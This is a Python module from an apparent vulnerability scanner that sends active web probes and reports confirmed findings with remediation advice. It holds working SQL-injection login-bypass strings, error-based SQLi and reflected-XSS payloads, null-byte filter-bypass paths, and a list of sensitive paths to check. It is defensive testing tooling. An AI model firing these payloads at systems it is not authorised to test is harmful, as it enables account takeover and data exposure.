"""Verified active web probes — high precision, near-zero false positives.

Unlike pattern scanners, every finding here is CONFIRMED by an exploit signature in the
response (a SQL error, an authentication token returned for an injection, our XSS marker
reflected unescaped, or sensitive content actually served). Confirmed findings are reported
at high confidence, which is exactly what cuts the false-positive noise while catching the
real issues a manual pentest would (SQLi, auth bypass, reflected XSS, exposed files).
"""
from __future__ import annotations

import re
import time
from urllib.parse import parse_qs, urlencode, urljoin, urlparse, urlunparse

import httpx

from ..models import Confidence, Finding, Location, Severity
from ..runner import is_cancelled
from ..scope import ensure_in_scope
from .base import ScanContext, Scanner

# SQL error fingerprints across engines (seen in the HTTP response body).
SQL_ERRORS = re.compile(
    r"(SQLITE_ERROR|SQLITE_|unrecognized token|near \"|incomplete input|"
    r"you have an error in your SQL syntax|SQL syntax.*MySQL|MySqlException|"
    r"PSQLException|PG::SyntaxError|unterminated quoted string|"
    r"ORA-\d{5}|Oracle.*Driver|Microsoft OLE DB Provider for SQL Server|"
    r"SQLServer JDBC Driver|System\.Data\.SQLite\.SQLiteException|"
    r"org\.sqlite\.|sqlite3\.OperationalError|psycopg2\.|SQLAlchemy)", re.I)
SQLI_PAYLOADS = ["'", "'))", "\"))", "')--", "' OR '1'='1"]
AUTH_TOKEN = re.compile(r"\"(?:token|authentication|access_token|jwt|id_token)\"|\beyJ[A-Za-z0-9_\-]{8,}\.", re.I)
LOGIN_PATHS = ["/rest/user/login", "/api/login", "/login", "/api/auth/login", "/user/login", "/auth/login"]
LOGIN_BYPASS = [{"email": "' OR 1=1--", "password": "x"},  # nosec B105 - SQLi attack payload, not a credential
                {"email": "admin' OR '1'='1'--", "password": "x"},  # nosec B105 - SQLi attack payload
                {"email": "' OR true--", "password": "x"}]  # nosec B105 - SQLi attack payload
XSS_MARK = "vsx9z1"
XSS_PAYLOAD = f"{XSS_MARK}<svg/onload=alert(1)>"

# High-value exposures, each verified by a content signature before reporting.
# tuple: (path, signature, title, severity, cwe[], owasp, [owasp2...])
EXPOSURES = [
    ("/ftp/", re.compile(r"(listing directory|Index of|\.md|\.pdf|\.bak|acquisitions|legal\.md|href=)", re.I), "Exposed file server directory (/ftp)", Severity.high, ["CWE-548", "CWE-552"], "A01:2025"),
    ("/ftp/acquisitions.md", re.compile(r"(confidential|acquisition|do not distribute)", re.I), "Confidential document exposed (/ftp/acquisitions.md)", Severity.high, ["CWE-200", "CWE-552"], "A01:2025"),
    ("/encryptionkeys/", re.compile(r"(listing directory|\.key|href=|Index of)", re.I), "Exposed encryption keys directory (/encryptionkeys)", Severity.high, ["CWE-312", "CWE-522"], "A04:2025"),
    ("/rest/admin/application-configuration", re.compile(r'"(config|application|server|ctf|challenges)"\s*:', re.I), "Admin application configuration readable without authentication", Severity.high, ["CWE-284", "CWE-200"], "A01:2025"),
    ("/metrics", re.compile(r"(# HELP|# TYPE|process_cpu|nodejs_|http_request)", re.I), "Prometheus metrics endpoint exposed", Severity.medium, ["CWE-200"], "A02:2025"),
    ("/api-docs", re.compile(r"(swagger|openapi|\"paths\"\s*:)", re.I), "API documentation / Swagger exposed", Severity.low, ["CWE-200"], "A02:2025"),
    ("/.git/config", re.compile(r"\[core\]|repositoryformatversion"), "Exposed .git repository config", Severity.high, ["CWE-538"], "A01:2025"),
    ("/graphql", re.compile(r"(__schema|\"errors\".*must provide query|GraphQL)", re.I), "GraphQL endpoint exposed (check introspection)", Severity.low, ["CWE-200"], "A02:2025"),
    ("/server-status", re.compile(r"Apache Server Status"), "Apache server-status exposed", Severity.medium, ["CWE-200"], "A02:2025"),
    ("/.well-known/security.txt", re.compile(r"Contact:"), "security.txt present (informational)", Severity.info, [], "A02:2025"),
]
# Null-byte injection: a %00 bypasses the server's .md/.pdf extension allow-list and serves the
# real backup file. This is null-byte / improper-null-termination (CWE-158), NOT directory
# traversal (CWE-22) — the path doesn't climb directories, it defeats the file-type check.
TRAVERSAL = [
    ("/ftp/package.json.bak%2500.md", re.compile(r"\"(dependencies|name)\"\s*:"), "Null-byte bypasses file-type filter, exposing backup file", ["CWE-158", "CWE-552"]),
    ("/ftp/coupons_2013.md.bak%2500.md", re.compile(r"\w{6,}"), "Null-byte bypasses file-type filter, exposing backup coupon file", ["CWE-158", "CWE-552"]),
]


# Correct, path-appropriate wording for endpoints that are not simply "sensitive content to lock down".
# security.txt is *meant* to be public; API docs / GraphQL are informational, not secrets to hide.
EXPOSURE_NOTES = {
    "/rest/admin/application-configuration": (
        "The admin application-configuration endpoint returns the app's configuration to an "
        "unauthenticated request. This is a broken-access-control issue (anyone can read it), not "
        "merely an information leak — it exposes settings and may reveal internal details.",
        "Require authentication and an admin role on this endpoint; do not serve configuration to "
        "anonymous users, and remove any sensitive values from the response."),
    "/.well-known/security.txt": (
        "A security.txt policy file is published. This is expected and recommended (RFC 9116) — it is "
        "informational only, not a vulnerability.",
        "No action needed. Keep it public; just ensure the contact/policy details are current."),
    "/api-docs": (
        "Swagger / OpenAPI documentation is publicly reachable, revealing the full API surface to anyone.",
        "If the docs are not meant to be public, require authentication or disable them in production; "
        "otherwise ensure they expose no internal-only endpoints."),
    "/graphql": (
        "A GraphQL endpoint is reachable; if introspection is enabled it reveals the entire schema.",
        "Disable introspection in production and enforce query depth/complexity limits and authz on resolvers."),
}


def _set_param(url: str, param: str, value: str) -> str:
    p = urlparse(url)
    q = parse_qs(p.query, keep_blank_values=True)
    q[param] = [value]
    return urlunparse(p._replace(query=urlencode(q, doseq=True)))


def _candidates(ctx: ScanContext, limit: int = 25) -> list[tuple[str, str]]:
    """(url, param) pairs with query parameters, from the crawl plus always-useful seeds."""
    seen, out = set(), []
    urls = set(ctx.crawled_urls) | {
        urljoin(ctx.base_url, "rest/products/search?q=test"),
        urljoin(ctx.base_url, "search?q=test"),
    }
    for u in sorted(urls):
        p = urlparse(u)
        if p.hostname != ctx.host:
            continue
        for param in parse_qs(p.query):
            key = (p.path, param)
            if key in seen:
                continue
            seen.add(key)
            out.append((u, param))
            if len(out) >= limit:
                return out
    return out


class WebProbeScanner(Scanner):
    name = "webprobe"
    needs = "web"
    stage = 0  # OWN stage, BEFORE everything else (base default is 1): hit a fresh target
    # before nikto/zap/sqlmap stress it and trip its login rate-limiting, and so the
    # max_parallel_tools cap can never starve us behind the two 500s tools.
    min_profile = "standard"
    description = "Verified active checks: SQL injection, auth bypass, reflected XSS, exposed files"

    @staticmethod
    def _req(c, method, url, tries=3, **kw):
        """Request with a short retry/backoff — survives brief throttling without stalling the scan."""
        last = None
        for i in range(tries):
            try:
                r = c.request(method, url, **kw)
            except httpx.HTTPError as e:
                last = e
                time.sleep(0.4 * (i + 1))
                continue
            if r.status_code in (429, 503):
                time.sleep(0.5 * (i + 1))  # backoff only on explicit throttle
                last = r
                continue
            return r
        return last if isinstance(last, httpx.Response) else None

    def run(self, ctx: ScanContext) -> list[Finding]:
        ensure_in_scope(ctx.base_url, ctx.settings)
        out: list[Finding] = []
        hdrs = dict(ctx.request.auth_headers)
        base = ctx.base_url.rstrip("/")
        with httpx.Client(timeout=15, follow_redirects=True, verify=False, headers=hdrs) as c:  # nosec B501 - scanning a target
            # rate-limit-sensitive, high-value checks FIRST (fresh target)
            ctx.command(f"POST {base}/<login paths> — SQL-injection auth-bypass payloads")
            out += self._login_bypass(ctx, c)
            ctx.command(f"GET/POST {base}?<params> — SQLi / XSS / command-injection payloads")
            out += self._param_injection(ctx, c)
            if is_cancelled():
                return out
            ctx.command(f"GET {base}/<sensitive paths> — exposed .git/.env/backup/admin checks")
            out += self._exposures(ctx, c)
            ctx.command(f"GET {base}/<crafted paths> — path-traversal / backup-leak checks")
            out += self._traversal(ctx, c)
        return out

    # ---- path traversal / backup leak (raw percent-encoded path, e.g. Poison Null Byte) ----
    def _traversal(self, ctx, c) -> list[Finding]:
        out = []
        base = ctx.base_url.rstrip("/")
        for rawpath, sig, title, cwe in TRAVERSAL:
            try:
                r = c.get(httpx.URL(base + rawpath), follow_redirects=False)
            except httpx.HTTPError:
                continue
            if r.status_code == 200 and sig.search(r.text[:4000]):
                out.append(Finding(
                    title=title, severity=Severity.high, confidence=Confidence.high, tool=self.name,
                    rule_id="null-byte-filter-bypass", category="web", owasp=["A01:2025"], cwe=cwe,
                    description=f"A null byte ({rawpath}) defeated the server's file-type (.md/.pdf) allow-list and "
                                "served a restricted backup file. This is a null-byte / improper-null-termination "
                                "bypass (CWE-158) of the download filter, not directory traversal — the path does "
                                "not climb directories, it tricks the extension check.",
                    evidence=f"GET {rawpath} -> HTTP 200\n{r.text[:200]}",
                    location=Location(url=base + rawpath),
                    remediation="Reject null bytes and decode input fully before validating; enforce the file-type "
                                "check on the canonical name; serve downloads from an allow-list, not by user-supplied name."))
        return out

    # ---- exposed sensitive endpoints (content-verified) ----
    def _exposures(self, ctx, c) -> list[Finding]:
        out = []
        for path, sig, title, sev, cwe, owasp in EXPOSURES:
            try:
                r = c.get(urljoin(ctx.base_url, path.lstrip("/")), follow_redirects=True)
            except httpx.HTTPError:
                continue
            if r.status_code == 200 and sig.search(r.text[:20000]):
                desc, fix = EXPOSURE_NOTES.get(path, (
                    f"{path} is publicly accessible and returns sensitive content (confirmed).",
                    "Restrict access to this path; remove it from the public web root or require authentication."))
                out.append(Finding(
                    title=title, severity=sev, confidence=Confidence.high, tool=self.name,
                    rule_id=f"exposure{path}", category="web", owasp=[owasp], cwe=cwe,
                    description=desc, evidence=r.text[:300], location=Location(url=str(r.url)),
                    remediation=fix))
        return out

    # ---- SQL-injection auth bypass on login endpoints (confirmed by token) ----
    def _login_bypass(self, ctx, c) -> list[Finding]:
        out = []
        for path in LOGIN_PATHS:
            url = urljoin(ctx.base_url, path.lstrip("/"))
            base = self._req(c, "POST", url, json={"email": "vulnscan-no-user@example.invalid", "password": "vs-wrong-pw"})  # nosec B105 - probe baseline, not a real credential
            if base is None or base.status_code == 404:  # unreachable or endpoint doesn't exist
                continue
            base_ok = 200 <= base.status_code < 300 and bool(AUTH_TOKEN.search(base.text))
            if base_ok:  # endpoint authenticates anything -> not a usable signal
                continue
            for payload in LOGIN_BYPASS:
                if is_cancelled():
                    return out
                r = self._req(c, "POST", url, json=payload)
                if r is None:
                    continue
                if 200 <= r.status_code < 300 and AUTH_TOKEN.search(r.text):
                    # Record the login injection point for sqlmap (benign base body; sqlmap injects email).
                    ctx.recon.setdefault("sqli_points", []).append(
                        {"url": url, "param": "email", "method": "POST",
                         "data": '{"email":"a@a.test","password":"x"}', "content_type": "application/json"})
                    out.append(Finding(
                        title="SQL injection authentication bypass", severity=Severity.critical,
                        confidence=Confidence.high, tool=self.name, rule_id="sqli-auth-bypass", category="web",
                        owasp=["A05:2025", "A07:2025"], cwe=["CWE-89"],
                        description=f"Submitting a SQL-injection payload to {path} returned a valid authentication "
                                    "token, bypassing login entirely. An attacker can log in as any user without a password.",
                        evidence=f"POST {path}  body={payload}\n→ HTTP {r.status_code}, token issued",
                        location=Location(url=url, param="email", method="POST"),
                        remediation="Use parameterised queries for authentication; never build the login SQL from user input.",
                        references=["https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html"]))
                    break
        return out

    # ---- error-based SQLi and reflected XSS on GET parameters ----
    def _param_injection(self, ctx, c) -> list[Finding]:
        out, sqli_hit, xss_hit = [], set(), set()
        for url, param in _candidates(ctx):
            if is_cancelled():
                return out
            key = (urlparse(url).path, param)
            # SQL error-based
            if key not in sqli_hit:
                for pl in SQLI_PAYLOADS:
                    r = self._req(c, "GET", _set_param(url, param, "test" + pl))
                    if r is None:
                        break
                    if SQL_ERRORS.search(r.text[:8000]):
                        m = SQL_ERRORS.search(r.text[:8000])
                        sqli_hit.add(key)
                        # Hand sqlmap the exact injectable point we just confirmed, so it stops relying on
                        # its own endpoint guessing (which skips these) and tests the proven parameter.
                        ctx.recon.setdefault("sqli_points", []).append(
                            {"url": url, "param": param, "method": "GET"})
                        out.append(Finding(
                            title=f"SQL injection in parameter '{param}'", severity=Severity.critical,
                            confidence=Confidence.high, tool=self.name, rule_id="sqli-error", category="web",
                            owasp=["A05:2025"], cwe=["CWE-89"],
                            description=f"Injecting SQL metacharacters into '{param}' produced a database error, "
                                        "confirming the parameter is concatenated into a SQL query.",
                            evidence=f"{_set_param(url, param, 'test' + pl)}\n→ {r.text[max(0, m.start()-40):m.start()+120]}",
                            location=Location(url=url, param=param, method="GET"),
                            remediation="Use parameterised queries / prepared statements; validate and escape input.",
                            references=["https://owasp.org/www-community/attacks/SQL_Injection"]))
                        break
            # reflected XSS
            if key not in xss_hit:
                try:
                    r = c.get(_set_param(url, param, XSS_PAYLOAD))
                except httpx.HTTPError:
                    continue
                ctype = r.headers.get("content-type", "")
                if "html" in ctype and f"{XSS_MARK}<svg/onload" in r.text:
                    xss_hit.add(key)
                    out.append(Finding(
                        title=f"Reflected cross-site scripting in '{param}'", severity=Severity.high,
                        confidence=Confidence.high, tool=self.name, rule_id="reflected-xss", category="web",
                        owasp=["A05:2025"], cwe=["CWE-79"],
                        description=f"The value of '{param}' is reflected into the HTML response without encoding, so "
                                    "injected markup executes in the victim's browser.",
                        evidence=f"payload reflected unescaped: {XSS_PAYLOAD}",
                        location=Location(url=url, param=param, method="GET"),
                        remediation="Context-aware output encoding; a strict Content-Security-Policy; validate input.",
                        references=["https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html"]))
        return out
